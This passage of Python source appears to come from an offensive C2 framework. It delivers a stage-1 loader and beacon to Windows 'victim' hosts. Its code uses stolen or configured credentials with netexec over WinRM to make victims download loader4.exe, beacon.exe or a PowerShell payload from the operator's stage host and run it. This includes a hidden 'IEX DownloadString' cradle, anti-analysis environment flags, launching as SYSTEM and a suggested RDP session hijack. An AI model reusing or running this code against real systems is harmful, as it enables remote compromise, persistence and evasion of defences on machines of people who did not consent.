        True when the target reads as a Windows host.
    """
    from modules.beacon_loop import _platform_from_os_json

    for directory in (sessions_dir, Path(SESSIONS_DIR)):
        if directory is None:
            continue
        platform = _platform_from_os_json(directory, target=target)
        if platform == "windows":
            return True
        if platform == "linux":
            return False
    try:
        from modules.world_model import read_state_dict

        host = (read_state_dict(Path(SESSIONS_DIR) / "world_model.json").get("hosts") or {}).get(target) or {}
        hint = str(host.get("os_hint", "") or "").lower()
        if "win" in hint:
            return True
        if "lin" in hint or "nix" in hint or "unix" in hint:
            return False
    except Exception:
        pass
    try:
        from core.config import load_payload

        payload = load_payload() or {}
        return str(payload.get("os_id", "") or "").strip() == "2"
    except Exception:
        return False


def _handoff_credentials(payload: dict, target: str = "", sessions_dir: Path | None = None) -> tuple[str, str]:
    """Resolve working credentials for the WinRM delivery channel.

    Args:
        payload: Loaded payload mapping (sealed values allowed).
        target: Victim host whose credentials are resolved.
        sessions_dir: Sessions directory holding the world model.

    Returns:
        ``(user, password)`` or empty strings when unavailable. A sealed
        value that cannot be decrypted never degrades into the ciphertext:
        the channel falls back to operator guidance instead.
    """
    host = str(target or payload.get("rhost", "") or payload.get("target", "") or "").strip()
    try:
        from core.credential_source import preferred_credential

        record = preferred_credential(
            host,
            payload=payload,
            sessions_dir=sessions_dir,
            purpose="winrm",
        )
        if record is not None and record.username and record.password:
            return record.username, record.password
    except Exception:
        pass
    user = str(payload.get("start_user", "") or "").strip()
    sealed = str(payload.get("start_pass", "") or "").strip()
    if not user or not sealed or sealed.startswith("CHANGE_ME"):
        return "", ""
    try:
        from core.credential_vault import unseal_value

        password = unseal_value(sealed)
    except Exception:
        log.warning("handoff: start_pass could not be unsealed; refusing WinRM auth with the ciphertext")
        return "", ""
    if not password:
        return "", ""
    return user, password


def _resolve_handoff_credentials(
    payload: dict, target: str = "", sessions_dir: Path | None = None
) -> tuple[str, str]:
    """Call the handoff credential seam tolerating legacy one-arg test patches."""
    try:
        return _handoff_credentials(payload, target, sessions_dir)
    except TypeError:
        try:
            return _handoff_credentials(payload, target)
        except TypeError:
            return _handoff_credentials(payload)


@contextlib.contextmanager
def _password_file(password: str) -> Iterator[str]:
    """Expose one password to netexec through an owner-only temp file.

    The child argv then carries the file path instead of the secret, so
    ``/proc/<pid>/cmdline`` and auditd execve logs never see the password.

    Args:
        password: Plaintext password, written once to an ``0600`` file.

    Yields:
        The absolute path of the secret file; removed on exit.

    Raises:
        OSError: When no writable memory-backed directory is available.
    """
    shm_dir = pathlib.Path(os.path.join(os.sep, "dev", "shm"))
    directory = shm_dir if shm_dir.is_dir() else pathlib.Path(tempfile.gettempdir())
    fd, path_name = tempfile.mkstemp(prefix="lzhandoff_", suffix=".pw", dir=str(directory))
    path = pathlib.Path(path_name)
    try:
        os.fchmod(fd, 0o600)
        with os.fdopen(fd, "wb") as handle:
            handle.write((password + "\n").encode("utf-8"))
        yield str(path)
    finally:
        try:
            path.unlink()
        except OSError:
            pass


def _winrm_run(
    target: str,
    user: str,
    password: str,
    command: str,
    timeout: int,
    flag: str,
) -> tuple[bool, str]:
    """Run one WinRM payload through netexec with the chosen shell flag.

    Args:
        target: Victim address.
        user: Local or domain username.
        password: Plaintext password (delivered to netexec through an
            owner-only file; never in argv or logs).
        command: Command line for the selected shell.
        timeout: Subprocess timeout seconds.
        flag: ``-x`` (cmd) or ``-X`` (PowerShell).

    Returns:
        ``(ok, output)`` — ok is True when netexec reports command
        execution success.
    """
    binary = next((tool for tool in _WINRM_TOOLS if shutil.which(tool)), "")
    if not binary:
        return False, ""
    try:
        with _password_file(password) as password_path:
            argv = [binary, "winrm", target, "-u", user, "-p", password_path, flag, command]
            from core.safe_exec import safe_run_argv

            completed = safe_run_argv(
                argv,
                timeout=timeout,
                capture_output=True,
            )
    except Exception as exc:
        return False, str(exc)
    output = (completed.stdout or "") + (completed.stderr or "")
    return completed.returncode == 0 and "Executed command" in output, output


def _winrm_exec(target: str, user: str, password: str, command: str, timeout: int) -> tuple[bool, str]:
    """Run one command over WinRM through netexec (cmd shell).

    Args:
        target: Victim address.
        user: Local or domain username.
        password: Plaintext password (delivered to netexec through an
            owner-only file; never in argv or logs).
        command: Windows command line for ``-x``.
        timeout: Subprocess timeout seconds.

    Returns:
        ``(ok, output)`` — ok is True when netexec reports command
        execution success.
    """
    return _winrm_run(target, user, password, command, timeout, "-x")


def _winrm_exec_ps(target: str, user: str, password: str, script: str, timeout: int) -> tuple[bool, str]:
    """Run one PowerShell script over WinRM through netexec.

    The loader is launched from PowerShell (``Start-Process`` with an
    argument array); wrapping that in ``cmd /c powershell -c "..."`` loses
    the inner quoting under netexec, so this variant passes the script
    directly with ``-X``.

    Args:
        target: Victim address.
        user: Local or domain username.
        password: Plaintext password (delivered through an owner-only file).
        script: PowerShell script text.
        timeout: Subprocess timeout seconds.

    Returns:
        ``(ok, output)`` — ok is True when netexec reports success.
    """
    return _winrm_run(target, user, password, script, timeout, "-X")


def _stage_host(payload: dict, target: str) -> str:
    """Return the host the victim can actually reach for stage fetches.

    ``c2_bind_address`` is the operator's chosen stage interface and wins
    when set; otherwise a UDP route lookup yields the local interface on
    the victim's network, then the payload ``lhost``. Keeping the bind
    address first preserves the known-good fallback stage URL.

    Args:
        payload: Live payload mapping.
        target: Victim address.

    Returns:
        The stage host, or an empty string when none resolves.
    """
    bind = str(payload.get("c2_bind_address", "") or "").strip()
    if not is_unspecified_bind(bind):
        return bind
    route = _reachable_source_ip(target).strip()
    if route:
        return route
    return str(payload.get("lhost", "") or "").strip()


def _anti_analysis_ps_prefix(payload: dict) -> str:
    """Return a PowerShell env prefix for the loader anti-analysis knobs.

    A lab build (``allow_vm_build``) skips every VM check at compile time,
    but a stale or engagement loader still honours the runtime flags, so
    the launch sets them explicitly. ``AA_SKIP_*`` is read either from the
    user environment or ``HKCU\\Environment`` by the loader.

    Args:
        payload: Live payload mapping.

    Returns:
        A ``$env:NAME='1';`` prefix safe to prepend inside a PowerShell
        ``-c`` command.
    """
    raw = payload.get("anti_analysis")
    aa = raw if isinstance(raw, dict) else {}
    lab = bool(aa.get("allow_vm_build"))
    flags = {
        "AA_SKIP_DEBUGGER": bool(aa.get("skip_debugger")) or lab,
        "AA_SKIP_BIOS": bool(aa.get("skip_bios")) or lab,
        "AA_SKIP_UPTIME": bool(aa.get("skip_uptime")) or lab,
        "AA_SKIP_RAM": bool(aa.get("skip_ram")) or lab,
    }
    return " ".join(f"$env:{name}='{1 if on else 0}';" for name, on in flags.items())


def _stage_listener_open(host: str, http_port: str) -> bool:
    """Return True when a TCP listener answers on the stage HTTP port.

    Args:
        host: Stage host advertised to the victim.
        http_port: Plain-HTTP stage port.

    Returns:
        True when either loopback or the stage host accepts a connection.
    """
    import socket

    try:
        port = int(http_port)
    except (TypeError, ValueError):
        return False
    for candidate in ("127.0.0.1", host):
        if not candidate:
            continue
        try:
            with socket.create_connection((candidate, port), timeout=0.5):
                return True
        except OSError:
            continue
    return False


def _ensure_stage_listener(payload: dict, tlog: Callable[[str], None]) -> bool:
    """Ensure the plain-HTTP stage listener serving ``/s/`` is running.

    The loader cannot speak TLS, so the handoff needs the HTTP listener
    even when the HTTPS C2 is already up. A fast TCP probe skips the
    headless start when the listener already answers.

    Args:
        payload: Live payload mapping.
        tlog: Log callback.

    Returns:
        True when the listener is reachable after the check.
    """
    c2_port = str(payload.get("c2_port", 4444) or 4444)
    http_port = str(payload.get("http_port", 8080) or 8080)
    host = _stage_host(payload, "") or "127.0.0.1"
    if _stage_listener_open(host, http_port):
        return True
    command = f"c2_server start --port {c2_port} --http-port {http_port}"
    ok = _run_headless_fallback(command, 120, tlog)
    if not ok:
        tlog(f"[handoff] could not confirm the HTTP stage listener on port {http_port}")
    return ok or _stage_listener_open(host, http_port)


def _compressloader_root() -> Path:
    """Return the CompressLoader build directory (overridable in tests).

    Returns:
        Path to the external CompressLoader tree.
    """
    return Path(__file__).resolve().parent.parent / "external/.exploit/CompressLoader"


def _compressloader_stale(payload: dict, sessions_dir: Path | None = None) -> bool:
    """Return True when the prebuilt loader4.exe must be rebuilt.

    A loader older than ``loader4.c`` (no GS-free PEB resolver) or built
    without the lab marker (``LZ_ALLOW_VM``) trips the anti-analysis gate
    on a VirtualBox lab and is why the stage silently falls back. Both the
    external build and the staged ``sessions/loader4.exe`` are checked.
    Only a lab build (``allow_vm_build``) forces the rebuild so engagement
    builds keep the operator's on-disk artefacts untouched.

    Args:
        payload: Live payload mapping.
        sessions_dir: Sessions directory holding the staged loader.

    Returns:
        True when the chain must rebuild the loader.
    """
    raw = payload.get("anti_analysis")
    aa = raw if isinstance(raw, dict) else {}
    if not bool(aa.get("allow_vm_build")):
        return False
    root = _compressloader_root()
    source = root / "loader4.c"
    binaries = [root / "loader4.exe", (sessions_dir or Path("sessions")) / "loader4.exe"]
    if not (root / "loader4.exe").is_file():
        return False
    for binary in binaries:
        if not binary.is_file():
            continue
        try:
            if source.is_file() and source.stat().st_mtime > binary.stat().st_mtime:
                return True
            blob = binary.read_bytes()
        except OSError:
            continue
        if b"LZ_PEB_RDGSBASE" not in blob:
            return True
        if b"LZ_ALLOW_VM" not in blob:
            return True
        if b"LZ_LOADER_BREAKAWAY" not in blob:
            return True
    return False


def _parse_certutil_hash(output: str) -> str:
    """Return the SHA-256 line printed by ``certutil -hashfile``.

    Args:
        output: WinRM command output.

    Returns:
        Lowercase 64-char hex digest, or "" when no hash line is present.
    """
    for line in (output or "").splitlines():
        candidate = line.replace(" ", "").strip().lower()
        if len(candidate) == 64 and all(char in "0123456789abcdef" for char in candidate):
            return candidate
    return ""


def _remote_loader_hash(target: str, user: str, password: str, tlog: Callable[[str], None]) -> str:
    """Hash the fetched loader on the target with certutil.

    Args:
        target: Victim address.
        user: WinRM user.
        password: WinRM password.
        tlog: Log callback.

    Returns:
        Lowercase SHA-256 hex digest, or "" when certutil is unavailable.
    """
    ok, output = _winrm_exec(
        target,
        user,
        password,
        "certutil -hashfile %TEMP%\\loader4.exe SHA256",
        _WINRM_VERIFY_TIMEOUT_S,
    )
    if not ok:
        tlog("[handoff] certutil hash check unavailable; keeping the size-only verification")
        return ""
    return _parse_certutil_hash(output)


def _parse_loader_size(output: str) -> int:
    """Return the staged loader size reported by a fetch command.

    Args:
        output: WinRM command output.

    Returns:
        The size in bytes, or 0 when the marker is absent.
    """
    for line in (output or "").splitlines():
        if "LOADER:" in line:
            try:
                return int(line.rsplit("LOADER:", 1)[1].strip().split()[0])
            except (IndexError, ValueError):
                continue
    return 0


def _deploy_windows_loader_winrm(
    payload: dict,
    tlog: Callable[[str], None],
    sessions_dir: Path,
    target: str,
    client_id: str = "",
) -> bool:
    """Deliver the stage-1 loader to a non-WinBox Windows host over WinRM.

    Downloads ``loader4.exe`` from the C2 stage endpoint with the inbox
    ``curl.exe`` (PS 5.1 cannot use ``-SkipCertificateCheck`` and its
    SChannel stack often cannot negotiate the C2 TLS profile), then fires
    the loader detached with the same argument shape the proven WinBox
    path uses.

    Args:
        payload: Live payload.json mapping.
        tlog: Log callback.
        sessions_dir: Sessions directory (status markers).
        target: Victim address.

    Returns:
        True when the loader was staged and launched (check-in pending),
        False when the channel was unavailable (caller falls back to
        operator guidance).
    """
    user, password = _resolve_handoff_credentials(payload, target, sessions_dir)
    if not user or not password:
        tlog(f"[handoff] no working credentials for WinRM delivery to {target}; falling back to guidance")
        return False
    # The stage URL must hit the interface that routes to the victim. Prefer
    # the live route lookup over a stale c2_bind_address from another lab net.
    lhost = _stage_host(payload, target)
    http_port = str(payload.get("http_port", 8080) or 8080)
    if not lhost:
        tlog("[handoff] cannot resolve a source address that routes to the target")
        return False
    # cmd quirks verified against the lab: `if not exist X cmd1 & cmd2`
    # binds BOTH commands to the if-body (verifier never ran), and the
    # closing paren of an `(A || B)` group is appended to the unquoted
    # URL (403 on /s/loader4.exe)). A flat single fetch plus an explicit
    # size report decides the outcome; both C2 listeners serve /s/.
    fetch = (
        'cmd /c curl.exe -s --max-time 20 -o "%TEMP%\\loader4.exe" '
        f"http://{lhost}:{http_port}/s/loader4.exe"
        ' & for %F in ("%TEMP%\\loader4.exe") do @echo LOADER:%~zF'
    )
    # loader4 main() requires argc==4|5 with SEPARATE argv entries
    # (<Host> <Port> <Resource> [FluctuationMode]); a single comma string
    # would be one argument and the loader exits after printing usage.
    # The VM escape is compile-time (allow_vm_build); no runtime knob.
    client_id = client_id or _handoff_client_id(target)
    fire_ps = (
        _anti_analysis_ps_prefix(payload)
        + "$env:LZ_CLIENT_ID='"
        + client_id
        + "'; $p = Join-Path $env:TEMP 'loader4.exe'; "
        + f"Start-Process -FilePath $p -ArgumentList '{lhost}','{http_port}','/s/payload.bin','2' -NoNewWindow; "
        + "Start-Sleep -Seconds 8"
    )
    staged_loader = sessions_dir / _LOADER_NAME
    staged_payload = sessions_dir / _STAGE_NAME
    force_build = _automated_beacon_needs_build(sessions_dir, payload)
    force_build = _compressloader_stale(payload, sessions_dir) or force_build
    if force_build or not staged_loader.is_file() or not staged_payload.is_file():
        if force_build:
            tlog("[handoff] staged config is not the automated client id; rebuilding beacon")
        if not _run_chain_prep(target, sessions_dir, tlog, force=force_build):
            tlog("[handoff] loader artefacts are still missing; refusing WinRM delivery")
            return False
    expected_size = staged_loader.stat().st_size if staged_loader.is_file() else 0
    if expected_size <= 0:
        tlog("[handoff] staged loader4.exe is missing; refusing WinRM delivery")
        return False
    tlog(f"[handoff] winrm delivery to {target} (user={user}, stage={lhost}:{http_port}, loader={expected_size}B)")
    ok, output = _winrm_exec(target, user, password, fetch, _WINRM_EXEC_TIMEOUT_S)
    size = _parse_loader_size(output)
    if not ok or size < 1024:
        # The HTTPS C2 may be up while the plain-HTTP stage listener is not.
        # Bring it up, then retry the curl fetch once.
        _ensure_stage_listener(payload, tlog)
        ok, output = _winrm_exec(target, user, password, fetch, _WINRM_EXEC_TIMEOUT_S)
        size = _parse_loader_size(output)
    if not ok or size < 1024:
        # curl.exe is inbox on Windows 10/Server 2019+, but some stripped
        # images lack it. Fall back to a plain-HTTP Invoke-WebRequest (no
        # TLS, so the PS 5.1 SChannel problem does not apply).
        ps_fetch = (
            "try { "
            f"Invoke-WebRequest -UseBasicParsing -Uri 'http://{lhost}:{http_port}/s/loader4.exe' "
            "-OutFile (Join-Path $env:TEMP 'loader4.exe') -TimeoutSec 20; "
            "Write-Output ('LOADER:' + (Get-Item (Join-Path $env:TEMP 'loader4.exe')).Length) "
            "} catch { Write-Output 'LOADER:0' }"
        )
        ok, output = _winrm_exec_ps(target, user, password, ps_fetch, _WINRM_EXEC_TIMEOUT_S)
        size = _parse_loader_size(output)
    if not ok or size < 1024:
        tail = (output or "").strip()[-300:].replace("\n", " | ")
        tlog(f"[handoff] winrm fetch failed (size={size}): {tail or 'no output'}")
        return False
    if size != expected_size:
        tlog(
            f"[handoff] winrm fetch size mismatch: target={size}B staged={expected_size}B; "
            "the target fetched a 404/error page, not the loader"
        )
        return False
    expected_hash = hashlib.sha256(staged_loader.read_bytes()).hexdigest()
    remote_hash = _remote_loader_hash(target, user, password, tlog)
    if remote_hash and remote_hash != expected_hash:
        tlog(
            f"[handoff] winrm fetch hash mismatch: target={remote_hash[:16]}.. "
            f"staged={expected_hash[:16]}..; refusing to fire a tampered loader"
        )
        return False
    if remote_hash:
        tlog("[handoff] winrm fetch verified by SHA-256")
    ok, output = _winrm_exec_ps(target, user, password, fire_ps, _WINRM_EXEC_TIMEOUT_S)
    if not ok:
        tail = (output or "").strip()[-300:].replace("\n", " | ")
        tlog(f"[handoff] loader launch failed: {tail or 'no output'}")
        return False
    tlog("[handoff] loader fetched and fired over WinRM; verifying process")
    ok, output = _winrm_exec(target, user, password, "tasklist", _WINRM_VERIFY_TIMEOUT_S)
    running = "loader4.exe" in (output or "").lower()
    if running:
        tlog("[handoff] loader4.exe confirmed running on the target; awaiting beacon check-in")
    else:
        tlog("[handoff] loader not visible yet — check-in may still land (stage wrap + fetch take a moment)")
    return True


"""Payload flag that probes the WHvP isolated execution environment after
the Windows beacon deploys (auto_pwn -> HyperLoader integration)."""

_CHAIN_PREP_STEPS: str = (
    "bind_http_port,c2_ready,beacon_build,loader_clone,loader_build,stage_wrap,stage_bin,stage_loader,serve"
)
_CHAIN_PREP_DEADLINE_S: float = 1800.0
_CHAIN_PREP_POLL_S: float = 15.0
_CHAIN_PREP_MTIME_SKEW_S: float = 5.0
_COMPRESSLOADER_CHECKIN_WAIT_S: float = 420.0
_LOADER_NAME: str = "loader4.exe"
_STAGE_NAME: str = "payload.bin"


def _flag(payload: dict, key: str) -> bool:
    """Coerce one payload knob into a boolean.

    Args:
        payload: Payload mapping.
        key: Knob name.

    Returns:
        True for truthy spellings.
    """
    value = payload.get(key)
    if isinstance(value, bool):
        return value
    return str(value or "").strip().lower() in ("true", "yes", "on", "1")


def _automated_beacon_needs_build(sessions_dir: Path, payload: dict) -> bool:
    """Return True when the staged beacon config is stale.

    Args:
        sessions_dir: Sessions directory holding the staged config.
        payload: Live payload mapping (optional ``beacon_client_id``).

    Returns:
        True when the config is missing, names another client, or embeds
        credentials that no longer match the live ``.c2_credentials.txt``.
    """
    config = sessions_dir / "implant_config_windows.json"
    try:
        data = json.loads(config.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return True
    if data.get("runtime_client_id") is not True:
        return True
    user, password = read_credentials(sessions_dir.parent / ".c2_credentials.txt")
    if not user or not password:
        return False
    return str(data.get("username", "") or "").strip() != user or str(data.get("password", "") or "") != password


def _chain_artifacts_fresh(loader: Path, stage: Path, since: float) -> bool:
    """Return True when both chain artefacts exist and were (re)built since ``since``.

    A forced chain prep must never report success from pre-existing
    artefacts: a stale ``loader4.exe``/``payload.bin`` embeds the previous
    C2 credentials and client id, so delivering it silently produces a
    stage that never checks in while the real rebuild is still running.

    Args:
        loader: Staged loader path.
        stage: Staged payload path.
        since: Wall-clock timestamp (``time.time()``) captured before the
            prep subprocess was spawned.

    Returns:
        True when both files exist with an mtime at or after ``since``
        (minus a small filesystem-skew allowance).
    """
    threshold = since - _CHAIN_PREP_MTIME_SKEW_S
    try:
        return (
            loader.is_file()
            and stage.is_file()
            and loader.stat().st_mtime >= threshold
            and stage.stat().st_mtime >= threshold
        )
    except OSError:
        return False


def _run_chain_prep(
    host: str,
    sessions_dir: Path,
    tlog: Callable[[str], None],
    force: bool = False,
) -> bool:
    """Run the delivery-prep steps of the compressloader chain, detached.

    Spawns ``lazyown.py --headless --run-chain`` with a ``--step`` filter so
    only the C2 build phase executes (beacon build, CompressLoader
    clone/build/wrap and staging — never the exploit entry steps: the
    foothold already exists), then polls for the staged artefacts.

    Args:
        host: Target address (``--target`` for the chain).
        sessions_dir: Sessions directory (prep log).
        tlog: Log callback.

    Returns:
        True when a fresh ``sessions/loader4.exe`` and ``sessions/payload.bin``
        were staged by this prep run.
    """
    loader = Path("sessions") / _LOADER_NAME
    stage = Path("sessions") / _STAGE_NAME
    if not force and loader.exists() and stage.exists():
        return True
    command = f"apt_chain apt_compressloader_beacon --target {host} --step {_CHAIN_PREP_STEPS} --no-checkpoint"
    log_path = sessions_dir / f"chain_prep_{_sanitize_filename(host)}.log"
    worker_args = [
        sys.executable,
        "-u",
        "lazyown.py",
        "--headless",
        "--json-output",
        "--run-chain",
        command,
    ]
    try:
        sessions_dir.mkdir(parents=True, exist_ok=True)
        tlog(f"[handoff] loader artefacts missing; running chain prep (may take minutes): {command}")
        env = {key: value for key, value in os.environ.items() if not key.lower().endswith("_proxy")}
        env["NO_PROXY"] = "*"
        env["no_proxy"] = "*"
        env["LAZYOWN_AUTO_CRYPTO"] = "0"
        started_at = time.time()
        with open(log_path, "ab", buffering=0) as log_file:
            subprocess.Popen(
                worker_args,
                stdin=subprocess.DEVNULL,
                stdout=log_file,
                stderr=subprocess.STDOUT,
                cwd=str(Path(__file__).resolve().parent.parent),
                env=env,
                start_new_session=True,
            )
    except OSError as exc:
        tlog(f"[handoff] chain prep spawn failed: {exc}")
        return False
    deadline = time.time() + _CHAIN_PREP_DEADLINE_S
    while time.time() < deadline:
        time.sleep(_CHAIN_PREP_POLL_S)
        if _chain_artifacts_fresh(loader, stage, started_at):
            tlog("[handoff] chain prep complete: fresh loader4.exe + payload.bin staged")
            return True
    fresh = _chain_artifacts_fresh(loader, stage, started_at)
    tlog(
        f"[handoff] chain prep deadline reached without fresh artefacts "
        f"(loader={loader.exists()} stage={stage.exists()} fresh={fresh}); inspect {log_path.name}"
    )
    return fresh


def _run_hyperloader_probe(target: str, tlog: Callable[[str], None]) -> None:
    """Probe the WHvP isolated execution environment on the lab guest.

    Runs the ``winbox_hyperloader_whvp`` atomic spec (clone, mingw
    cross-compile, VirtIO-FS staging, guest exec) so the handoff leaves
    hypervisor-isolation evidence alongside the beacon. Never raises.

    Args:
        target: Target address.
        tlog: Log callback.
    """
    try:
        completed = subprocess.run(
            [
                sys.executable,
                "-m",
                "modules.atomic_exploit_bridge",
                "run",
                "--id",
                "winbox_hyperloader_whvp",
                "--rhost",
                target,
                "--feed",
            ],
            capture_output=True,
            text=True,
            timeout=600,
            cwd=str(Path(__file__).resolve().parent.parent),
        )
        output = (completed.stdout or "") + (completed.stderr or "")
        tlog(f"[handoff] hyperloader probe exit={completed.returncode}: {output.strip()[-400:]}")
    except Exception as exc:
        tlog(f"[handoff] hyperloader probe failed: {exc}")


def _deploy_windows_loader(
    payload: dict,
    tlog: Callable[[str], None],
    sessions_dir: Path,
    target: str,
    client_id: str = "",
) -> bool:
    """Launch the Windows loader through WinRM or the WinBox guest agent.

    The guest agent runs as SYSTEM, so the detached loader (and the
    beacon it reflects in memory) inherits SYSTEM. The caller is
    responsible for waiting for a real C2 check-in and only then marking
    the handoff deployed.

    Args:
        payload: Live payload.json mapping (lhost, http_port).
        tlog: Log callback.
        sessions_dir: Sessions directory (status markers).
        target: Target address.

    Returns:
        True when a delivery channel accepted the launch, False otherwise.
    """
    from modules import winbox_gym

    status = winbox_gym.vm_status() or {}
    vm_ip = str(status.get("ip", "") or "")
    if vm_ip != target:
        if _deploy_windows_loader_winrm(payload, tlog, sessions_dir, target, client_id):
            return True
        tlog(
            f"[handoff] {target} is not the WinBox lab VM (agent IP {vm_ip or 'unknown'}) and "
            "the WinRM channel is unavailable — stage the delivery with "
            "`apt_chain apt_compressloader_beacon deliver=winrm` and paste the one-liner "
            "in the shell"
        )
        tlog(
            f"[handoff] alternative delivery channels for {target}: RDP named-pipe "
            "session hijack (win_rdp_pipe_hijack, T1563.001 — CVE-2022-21893/24533 "
            "lineage: hijack a connected session with tscon /dest, or ride the "
            "TSVCPIPE virtual channel) once an interactive RDP foothold exists"
        )
        return False
    lhost = _stage_host(payload, target)
    http_port = str(payload.get("http_port", 8080) or 8080)
    if not lhost:
        tlog("[handoff] cannot resolve a source address that routes to the target")
        return False
    force_build = _automated_beacon_needs_build(sessions_dir, payload)
    force_build = _compressloader_stale(payload, sessions_dir) or force_build
    if force_build:
        tlog("[handoff] staged config is not the automated client id; rebuilding beacon")
    if not _run_chain_prep(target, sessions_dir, tlog, force=force_build):
        return False
    _ensure_stage_listener(payload, tlog)
    client_id = client_id or _handoff_client_id(target)
    loader = sessions_dir / _LOADER_NAME
    tlog("[handoff] uploading loader over VirtIO-FS (guest agent runs as SYSTEM)")
    upload = winbox_gym.run_cli(["upload", str(loader)], timeout=180)
    if not upload.get("ok"):
        tlog(f"[handoff] loader upload failed: {str(upload.get('output'))[-200:]}")
        return False
    launch = winbox_gym.run_cli(
        [
            "exec",
            "--timeout",
            "120",
            "powershell",
            "-c",
            f"{_anti_analysis_ps_prefix(payload)}$env:LZ_CLIENT_ID='{client_id}'; Start-Process",
            "Z:\\loader4.exe",
            "-ArgumentList",
            f"'{lhost}','{http_port}','/s/payload.bin','2'",
            "-WindowStyle",
            "Hidden",
        ],
        timeout=180,
    )
    if not launch.get("ok"):
        tlog(f"[handoff] loader launch failed: {str(launch.get('output'))[-200:]}")
        return False
    tlog(f"[handoff] loader detached as SYSTEM; beacon pulls /s/payload.bin from {lhost}:{http_port}")
    verify = winbox_gym.run_cli(["exec", "--timeout", "60", "tasklist"], timeout=120)
    running = _LOADER_NAME in str(verify.get("output") or "").lower()
    if running:
        tlog("[handoff] loader4.exe confirmed running on the guest (SYSTEM); awaiting beacon check-in")
    else:
        tlog("[handoff] loader not visible yet — check-in may still land (stage wrap + fetch take a moment)")
    if _flag(payload, WINDOWS_LOADER_KNOB):
        tlog("[handoff] probing the WHvP isolated execution environment (loop_windows_hyperloader)")
        _run_hyperloader_probe(target, tlog)
    return True


_WINDOWS_CVE_FALLBACK: str = "CVE-2022-22077"
_WINDOWS_FALLBACK_TIMEOUT_S: int = 900


def _run_headless_fallback(command: str, timeout_s: int, tlog: Callable[[str], None]) -> bool:
    """Run one LazyOwn headless command for a Windows delivery fallback.

    Args:
        command: Shell command line to execute (no shell interpolation here).
        timeout_s: Wall-clock budget.
        tlog: Log callback.

    Returns:
        True when the headless command exited zero.
    """
    from core.safe_exec import safe_run_argv

    argv = [sys.executable, "-u", "lazyown.py", "--headless", "--json-output", "--command", command]
    tlog(f"[handoff] fallback: {command}")
    try:
        completed = safe_run_argv(
            argv,
            timeout=float(timeout_s),
            extra_env={"NO_PROXY": "*", "no_proxy": "*", "LAZYOWN_AUTO_CRYPTO": "0"},
        )
    except Exception as exc:
        tlog(f"[handoff] fallback command failed: {exc}")
        return False
    output = ((completed.stdout or "") + (completed.stderr or "")).strip()
    if output:
        tlog(f"[handoff] fallback output: {output[-300:]}")
    return completed.returncode == 0


def _fallback_stage_endpoint(payload: dict, target: str) -> tuple[str, str]:
    """Return ``(host, http_port)`` for fallback stage URLs."""
    return _stage_host(payload, target), str(payload.get("http_port", 8080) or 8080)


def _deploy_windows_cve22077(
    payload: dict,
    tlog: Callable[[str], None],
    sessions_dir: Path,
    target: str,
    client_id: str = "",
) -> bool:
    """Deliver the CVE-2022-22077 PowerShell fallback over WinRM."""
    user, password = _resolve_handoff_credentials(payload, target, sessions_dir)
    if not user or not password:
        return False
    if not _run_headless_fallback(f"lazy_addon run {_WINDOWS_CVE_FALLBACK}", _WINDOWS_FALLBACK_TIMEOUT_S, tlog):
        return False
    ps1 = sessions_dir / "payload.ps1"
    if not ps1.is_file() or ps1.stat().st_size <= 0:
        tlog("[handoff] CVE-2022-22077 fallback produced no sessions/payload.ps1")
        return False
    host, port = _fallback_stage_endpoint(payload, target)
    if not host:
        return False
    url = f"http://{host}:{port}/s/payload.ps1"
    client_id = client_id or _handoff_client_id(target)
    command = (
        'cmd /c start "" /b powershell -nop -w hidden -c "'
        f"$env:LZ_CLIENT_ID='{client_id}'; "
        f"IEX (New-Object Net.WebClient).DownloadString('{url}')\""
    )
    tlog(f"[handoff] CVE-2022-22077 fallback: downloading {url} over WinRM")
    ok, output = _winrm_exec(target, user, password, command, _WINRM_EXEC_TIMEOUT_S)
    if not ok:
        tlog(f"[handoff] CVE-2022-22077 fallback failed: {(output or '')[-300:]}")
        return False
    tlog("[handoff] CVE-2022-22077 payload fired over WinRM; awaiting beacon check-in")
    return True


def _deploy_windows_beacon_only(
    payload: dict,
    tlog: Callable[[str], None],
    sessions_dir: Path,
    target: str,
    client_id: str = "",
) -> bool:
    """Deliver ``beacon.exe`` alone ("beacon only") over WinRM.

    The stub only fetches the stage-2 ciphertext; it does not perform the
    reflective injection by itself on this lab, so the direct fallback
    prefers the full ``beacon.exe`` that the operator verified manually.
    If it is absent, fall back to ``stub.exe`` for compatibility.

    Args:
        payload: Live payload mapping.
        tlog: Log callback.
        sessions_dir: Sessions directory (staged artefacts).
        target: Victim address.

    Returns:
        True when the binary was fetched and launched over WinRM.
    """
    user, password = _resolve_handoff_credentials(payload, target, sessions_dir)
    if not user or not password:
        return False
    host, _http_port = _fallback_stage_endpoint(payload, target)
    if not host:
        return False
    beacon = sessions_dir / "beacon.exe"
    if not beacon.is_file():
        source = Path(__file__).resolve().parent.parent / "external/.exploit/beacon/beacon.exe"
        try:
            if source.is_file():
                sessions_dir.mkdir(parents=True, exist_ok=True)
                shutil.copy2(source, beacon)
                tlog(f"[handoff] staged beacon.exe from {source}")
        except OSError as exc:
            tlog(f"[handoff] could not stage beacon.exe: {exc}")
    if not beacon.is_file() or beacon.stat().st_size <= 0:
        tlog("[handoff] beacon-only fallback has no sessions/beacon.exe")
        return False
    if _automated_beacon_needs_build(sessions_dir, payload):
        tlog("[handoff] staged beacon credentials/key are stale; rebuilding before delivery")
        if not _run_chain_prep(target, sessions_dir, tlog, force=True):
            tlog("[handoff] beacon rebuild failed; refusing stale direct fallback")
            return False
    _winrm_exec(
        target,
        user,
        password,
        'powershell -nop -c "Get-Process -Name beacon* -ErrorAction SilentlyContinue | Stop-Process -Force"',
        _WINRM_VERIFY_TIMEOUT_S,
    )
    from core.c2_keyring import forget_client_key

    client_id = client_id or _handoff_client_id(target)
    forget_client_key(client_id, sessions_dir)
    c2_port = str(payload.get("c2_port", 4444) or 4444)
    expected = beacon.stat().st_size
    url = f"https://{host}:{c2_port}/s/beacon.exe"
    remote = rf"%USERPROFILE%\Documents\{client_id}.exe"
    fetch = f'cmd /c curl.exe -s -k --max-time 20 -o "{remote}" {url} & for %F in ("{remote}") do @echo BEACON:%~zF'
    tlog(f"[handoff] beacon-only fallback: fetching {url} over WinRM")
    ok, output = _winrm_exec(target, user, password, fetch, _WINRM_EXEC_TIMEOUT_S)
    size = 0
    for line in (output or "").splitlines():
        if "BEACON:" in line:
            try:
                size = int(line.rsplit("BEACON:", 1)[1].strip())
            except ValueError:
                size = 0
    if not ok or size != expected:
        tlog(f"[handoff] beacon-only fetch failed (target={size}B staged={expected}B)")
        return False
    fire = f'cmd /c "{remote}"'
